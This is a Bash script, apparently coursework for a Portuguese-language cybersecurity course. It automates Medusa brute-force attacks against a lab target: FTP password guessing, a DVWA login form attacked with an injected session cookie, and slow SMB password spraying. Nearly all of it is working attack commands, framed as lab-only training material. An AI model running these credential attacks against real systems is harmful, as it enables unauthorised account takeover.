#!/usr/bin/env bash
# =============================================================================
#  ataque-medusa.sh — Executa os 3 cenarios de forca bruta com Medusa
# =============================================================================
#  Uso EXCLUSIVAMENTE educacional, em laboratorio isolado e autorizado.
#  NAO use contra sistemas de terceiros. (DIO - Formacao Cybersecurity)
#
#  Uso:   ./ataque-medusa.sh <IP_DO_ALVO> [PHPSESSID]
#  Ex.:   ./ataque-medusa.sh 192.168.56.102 abcd1234ef567890
# =============================================================================

set -uo pipefail

# ---- Validacao do argumento -------------------------------------------------
if [ "$#" -lt 1 ]; then
    echo "Uso: $0 <IP_DO_ALVO> [PHPSESSID]"
    echo "Ex.: $0 192.168.56.102 abcd1234ef567890"
    exit 1
fi

ALVO="$1"
PHPSESSID="${2:-COLOQUE_SEU_PHPSESSID_AQUI}"

# Localiza a pasta de wordlists relativa a este script.
DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
WL="${DIR}/wordlists"

echo "============================================================"
echo " ALVO: ${ALVO}"
echo " Wordlists em: ${WL}"
echo "============================================================"

# ---- Cenario 1: FTP ---------------------------------------------------------
echo ""
echo "[ CENARIO 1 ] Forca bruta em FTP (porta 21)"
# -h host | -U lista de usuarios | -P lista de senhas | -M modulo
# -t 4 threads | -f para no 1o sucesso por host | -v 4 verbosidade
medusa -h "${ALVO}" \
    -U "${WL}/usuarios.txt" \
    -P "${WL}/senhas.txt" \
    -M ftp -t 4 -f -v 4

# ---- Cenario 2: Formulario Web (DVWA, nivel Low) ----------------------------
echo ""
echo "[ CENARIO 2 ] Forca bruta em formulario web (DVWA / modulo web-form)"
echo "    (requer DVWA em nivel Low e um PHPSESSID valido)"
# &USER& e &PASS& sao substituidos pelas tentativas.
# DENY-SIGNAL: string que indica falha de login.
# HEADER: injeta o cookie de sessao capturado no navegador.
medusa -h "${ALVO}" \
    -U "${WL}/usuarios.txt" \
    -P "${WL}/senhas.txt" \
    -M web-form \
    -m FORM:"/dvwa/vulnerabilities/brute/index.php" \
    -m FORM-DATA:"GET?username=&USER&&password=&PASS&&Login=Login" \
    -m DENY-SIGNAL:"Username and/or password incorrect." \
    -m HEADER:"Cookie: PHPSESSID=${PHPSESSID}; security=low" \
    -t 2 -f -v 4

# ---- Cenario 3: Password Spraying em SMB ------------------------------------
echo ""
echo "[ CENARIO 3 ] Password spraying em SMB (modulo smbnt)"
echo "    Testa senhas comuns contra varios usuarios, 1 thread (lento/furtivo)."
# -P aponta para um dicionario CURTO de senhas comuns; -t 1 espaça as tentativas.
medusa -h "${ALVO}" \
    -U "${WL}/usuarios.txt" \
    -P "${WL}/senhas-comuns.txt" \
    -M smbnt -t 1 -v 4

echo ""
echo "[+] Todos os cenarios concluidos. Valide os acessos encontrados."
